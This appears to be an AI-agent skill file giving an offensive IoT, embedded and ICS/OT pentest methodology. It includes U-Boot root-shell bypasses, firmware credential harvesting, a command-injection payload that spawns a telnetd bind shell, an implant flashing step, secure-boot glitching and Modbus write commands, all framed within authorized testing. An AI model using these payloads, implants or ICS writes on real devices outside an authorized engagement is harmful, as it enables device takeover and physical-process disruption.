---
name: offensive-iot
description: 'Attacks IoT and embedded devices from silicon to cloud — consumer smart-home
  gear, routers/cameras, and ICS/OT field devices. Covers hardware recon and debug-port
  access (UART console drop, JTAG/SWD, SPI-NOR/eMMC/NAND dumping, chip-off), firmware
  acquisition (vendor portal, OTA MITM, flash dump) and extraction with binwalk / unsquashfs
  / jefferson / ubireader, static triage for hardcoded creds and vulnerable busybox/dropbear/
  GoAhead CGIs, U-Boot and secure-boot bypass including voltage/EM fault injection with
  ChipWhisperer, runtime attacks on embedded Linux/RTOS (/dev/mem, MTD writes), and the
  ICS/OT protocol layer — unauthenticated Modbus, BACnet, S7, OPC-UA, and MQTT/CoAP brokers.
  Use for an IoT/embedded pentest, a smart-home or router assessment, ICS/OT field testing,
  or firmware vulnerability research. Activates for UART, JTAG, binwalk, SquashFS, U-Boot,
  secure boot, glitching, Modbus, BACnet, S7, OPC-UA, and MQTT.

  '
domain: cybersecurity
subdomain: iot-security
tags:
- firmware
- UART
- JTAG
- binwalk
- U-Boot
- fault-injection
- Modbus
- OPC-UA
- MQTT
- ICS-OT
- ATT&CK-T1200
- ATT&CK-T1542
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1200
- T1542
- T1040
- T1078.001
- T1557
related_skills:
- offensive-bluetooth-ble
- offensive-zigbee-thread-matter
- offensive-lorawan-sub-ghz
- offensive-mobile
---
# Offensive: IoT & Embedded Devices

## When to Use

Use this skill when the target is a physical device with a network stack: a smart-home hub,
IP camera, router, medical/industrial sensor, or an ICS/OT field device (PLC, RTU, building
controller). Unlike a web app, you often hold the hardware — which unlocks recon paths (debug
ports, flash dumps) that no remote attacker gets, and lets you find the bug once and exploit
the whole fleet.

High-value targets and where the bugs live:

- **Anything with a UART header and an unauthenticated bootloader** — a serial console drop is
  root in five minutes.
- **Consumer Linux IoT running GoAhead/Boa/mini_httpd CGIs** — abandoned codebases with command
  injection on nearly every parameter.
- **The cloud + companion-app pair** — most modern IoT compromise is device-claim IDOR and
  broker ACL gaps, not the silicon (pivot to offensive-mobile).
- **ICS/OT protocols with no authentication by design** — Modbus, BACnet, S7 write commands
  execute for anyone who can reach the port. High physical-impact, so tread carefully.

**Authorization:** embedded work is destructive-adjacent (desoldering, glitching, flashing) and
ICS writes can move physical actuators. Confirm the specific device, whether hardware
teardown is permitted, and — for OT — that write/PLC-control testing is explicitly in scope and
scheduled with plant safety. When in doubt on OT, read-only.

## Prerequisites

- USB-UART adapter (FT232/CP2102), logic analyzer (Saleae/DSLogic), multimeter.
- SPI flash programmer (CH341A cheap; XGecu T48 for NAND/eMMC), SOIC-8 test clip, hot-air for chip-off.
- JTAG/SWD probe (J-Link, Black Magic Probe) + `openocd`.
- `binwalk`, `squashfs-tools`, `jefferson`, `ubi_reader`, `flashrom`, `ghidra`.
- For radios/OT: an SDR (HackRF/RTL-SDR) and `pymodbus`, `mosquitto-clients`, `coap-client`.
- For secure-boot work: ChipWhisperer-Lite/Husky or PicoEMP for fault injection.

## The Hardware Gate (read first — non-negotiable)

**A recovered firmware image or an identified debug pad is not compromise — a shell, a
recovered secret, or an executed command is.** Ground every claim in what you actually got, and
never brick a device you can't restore.

**NOT a result:**
- "The device has a UART/JTAG header" — access potential, not access. Prove the console drops.
- "binwalk found a private key" — a key in firmware only matters if it is *used* (signing,
  TLS, an API) and still valid. Confirm the usage.
- "This busybox version maps to a CVE" — a version banner is a hypothesis; vendors backport.
  Trigger the bug or say "suspected."

**IS a result:**
- A root shell (UART console, telnet default creds, or CGI command injection returning output).
- A hardcoded credential/key demonstrated working against the live device or its cloud API.
- An accepted unsigned image (secure-boot bypass) or an executed ICS write on an in-scope PLC.

**Backup discipline:** dump and archive the *original* flash before you write anything. Verify
the dump (`file`, entropy, mount) so you have a restore path.

## Workflow

### Step 1 — Physical recon: identify SoC, flash, debug pads
Photograph the PCB (both sides). Read chip markings: SoC vendor (Realtek/MediaTek/Espressif/
Broadcom/NXP/STM32), flash type (SOIC-8 = SPI NOR, BGA = eMMC, TSOP = NAND). Find labeled test
points: `TX RX GND VCC` (UART), `TCK TMS TDO TDI RST` (JTAG), `SWDIO/SWCLK` (SWD). Use the
multimeter to find GND and the 3.3V rail before connecting anything.

### Step 2 — UART console drop
Find the baud, then read the boot log for a shell or a bootloader prompt:
```bash
for b in 9600 19200 38400 57600 115200 230400 460800 921600; do
  echo "=== $b ==="; timeout 5 picocom -b $b /dev/ttyUSB0 | tee uart_$b.log
done
grep -lE "U-Boot|Linux version|console|login:" uart_*.log
```
At the U-Boot autoboot countdown, mash a key and drop to `=>`, then hand yourself a root shell:
```text
Hit any key to stop autoboot:  0
=> printenv                                  # boot args, often reveals partitions/keys
=> setenv bootargs ${bootargs} init=/bin/sh  # kernel boots straight to a root shell, no login
=> boot
```

### Step 3 — Dump the firmware
```bash
# SPI NOR in-circuit (hold SoC in reset to avoid bus contention). Take TWO dumps and diff them.
flashrom -p ch341a_spi -r fw1.bin && flashrom -p ch341a_spi -r fw2.bin
cmp fw1.bin fw2.bin && file fw1.bin        # identical = clean read
```
eMMC: desolder to a BGA-153/169→SD adapter and read over a USB card reader. NAND needs ECC
handling (`nanddump` then `ubireader`/`yaffshiv`). No pads? Capture the OTA:
```bash
sudo create_ap wlan0 eth0 IoTLab                 # captive AP for the device
mitmproxy --mode transparent --showhost --ssl-insecure   # grab the update URL, download direct
```

### Step 4 — Extract and statically triage
```bash
binwalk -Me fw1.bin                        # recursive extraction
binwalk -E fw1.bin                         # entropy: flat high = encrypted/compressed
unsquashfs -d rootfs _fw1.bin.extracted/*.squashfs   # or jefferson / ubireader_extract_files
# Quick wins in the rootfs:
grep -RIEn "BEGIN (RSA |EC )?PRIVATE KEY|api[_-]?key|secret|passwd|root:[^*]:" rootfs/
cat rootfs/etc/passwd rootfs/etc/shadow
find rootfs -perm -4000 -type f                    # setuid binaries
rootfs/bin/busybox 2>&1 | head -1                  # version -> known-CVE hypothesis
find rootfs -iname "goahead" -o -iname "boa" -o -iname "mini_httpd" -o -iname "lighttpd*"
```

### Step 5 — Audit CGIs / web admin for command injection
GoAhead/Boa/mini_httpd CGIs are usually plain ELF (MIPS/ARM). Load in Ghidra and hunt
`system()`/`popen()`/`sprintf`-then-`system` on query-string args:
```bash
file rootfs/www/cgi-bin/*.cgi
# In Ghidra, follow tainted params into system(); typical live payload:
```
```http
POST /goform/setSysAdm HTTP/1.1
Cookie: SESSIONID=...
admin_user=admin&admin_pwd=x;telnetd -l /bin/sh -p 4444;
```

### Step 6 — Runtime access & persistence (with a root shell)
```bash
# Default creds first — try root/<serial number>, admin/admin, root/<empty>, support/support
# Re-flash a partition from runtime:
cat /proc/mtd
mtd_debug write /dev/mtd2 0 0x10000 implant.bin
# Old kernels without CONFIG_STRICT_DEVMEM: /dev/mem is R/W physical memory = full compromise
```

### Step 7 — Bootloader / secure-boot bypass
Signed-image devices: try downgrade to an older signed image with a known kernel CVE, check for
unblown anti-rollback fuses, or glitch the signature check:
```text
Tool: ChipWhisperer-Husky / PicoEMP    Target: bootrom/U-Boot signature-check instruction
1. Locate the check window via UART timing or a power trace
2. Apply a voltage-drop / EM pulse at that offset
3. Sweep delay + width; success = corrupted check accepts an unsigned image
```

### Step 8 — ICS/OT protocol layer (read-only unless scoped)
```python
# Modbus/TCP 502 — no auth in the protocol
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient('10.0.0.5', port=502)
print(c.read_holding_registers(0, count=20, slave=1).registers)   # READ is safe recon
# c.write_register(40, 1, slave=1)   # WRITE moves the process — only if explicitly authorized
```
```bash
mosquitto_sub -h target.broker -t '#' -v          # wildcard: dumps every retained topic (secrets, control)
coap-client -m get coap://device/.well-known/core # CoAP resource discovery (DTLS often PSK-in-firmware)
# BACnet who-is (UDP/47808), S7 via snap7, OPC-UA endpoints often accept "None" security policy
```

## Protocol & Interface Reference

| Interface / Protocol | Attack | Note |
|----------------------|--------|------|
| UART | Console drop / `init=/bin/sh` | Fastest root; look for the U-Boot countdown |
| JTAG/SWD | Halt + `flash read_bank` dump | Blocked if RDP/read-out protection is set |
| SPI NOR (flashrom) | In-circuit or socket dump | Two dumps + `cmp` to confirm a clean read |
| Modbus/BACnet/S7 | Unauthenticated read/write | Protocol has no auth; WRITE moves physical process |
| MQTT | `sub '#'` retained dump / cmd replay | Broker ACLs frequently absent by default |
| OPC-UA | Anonymous browse; weak/self-signed certs | Many deployments run security policy `None` |

## Validation Gate (before reporting)

Confirm all three — this is the grounding gate that separates a finding from a teardown photo:

1. **What did you actually get?** A shell (show the prompt), a credential/key working against
   the live device or cloud, an accepted unsigned image, or an executed ICS command. Not "there
   is a UART pad" or "binwalk found a key."
2. **What does the victim lose?** Fleet-wide root (hardcoded key), remote takeover (CGI RCE +
   internet exposure), physical-process control (ICS write), or cross-device pivot via the hub.
   State the pre-conditions: physical access? same LAN? authed cloud account?
3. **Reproducible in scope?** Model + firmware version recorded, the device restored to working
   order, and a second operator can repeat it. CVE-eligible? Note the vendor PSIRT / ICS-CERT path.

## Key Concepts

| Term | Definition |
|------|-----------|
| **UART console** | Serial debug port; often drops to a root shell or an unlocked U-Boot prompt |
| **U-Boot** | Common embedded bootloader; `setenv bootargs init=/bin/sh` = root when unprotected |
| **SquashFS** | The read-only rootfs of most consumer Linux IoT; extracted with `unsquashfs` |
| **Secure boot** | Signature chain over bootloader/kernel; bypassed via downgrade, rollback, or glitch |
| **Fault injection** | Voltage/EM glitch that corrupts a signature/check instruction to accept bad input |
| **Modbus / S7 / BACnet** | ICS/OT protocols with no built-in auth; reads are recon, writes move actuators |

## Tools & Systems

- **flashrom / CH341A / XGecu T48** — dump SPI NOR, NAND, and eMMC flash.
- **binwalk + unsquashfs / jefferson / ubireader** — carve and mount firmware filesystems.
- **openocd + J-Link/Black Magic Probe** — JTAG/SWD halt, memory read, MCU flash dump.
- **Ghidra** — reverse MIPS/ARM CGIs and MCU binaries for injection/overflow.
- **ChipWhisperer / PicoEMP** — voltage and EM fault injection for secure-boot bypass.
- **pymodbus / mosquitto-clients / coap-client / snap7** — ICS/OT and IoT protocol interaction.

## Common Pitfalls

- **Bricking without a backup.** Always dump and verify the original flash before writing — no
  restore path means a dead device and a dead engagement.
- **Version→CVE as a finding.** A busybox/dropbear/OpenSSL banner is a hypothesis; vendors
  backport fixes silently. Trigger it or label it "suspected."
- **Keys-in-firmware hype.** A private key only matters if it is actually used and still valid;
  many are test keys or unused. Prove the usage.
- **Writing to OT out of scope.** A Modbus/S7 write can spin a motor or trip a breaker. Reads
  are recon; writes need explicit authorization and plant coordination.
- **Assuming the fleet from one unit.** Firmware revisions and fuse settings differ across
  production batches — test the actual in-scope hardware.
- **Ignoring the cloud/app pair.** The device may be hard, but device-claim IDOR and open MQTT
  brokers hand you every unit at once — pivot to offensive-mobile.

## Related Skills & Chains

- **offensive-bluetooth-ble** — the BLE control channel on smart-home devices; pair after a firmware dump reveals the GATT model.
- **offensive-zigbee-thread-matter** — mesh commissioning attacks against the hub you rooted; pivot to adjacent devices.
- **offensive-lorawan-sub-ghz** — long-range telemetry and sub-GHz replay for industrial/utility IoT.
- **offensive-mobile** — decompile the companion app for cloud API base URLs, broker creds, and the device-claim flow.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Methodology synthesized from public
embedded-security research (OWASP ISVS / IoT Top 10, the IoT Hackers Handbook, and CISA ICS-CERT
advisories). Source: github.com/SnailSploit/offensive-checklist/blob/main/iot-embedded.md*
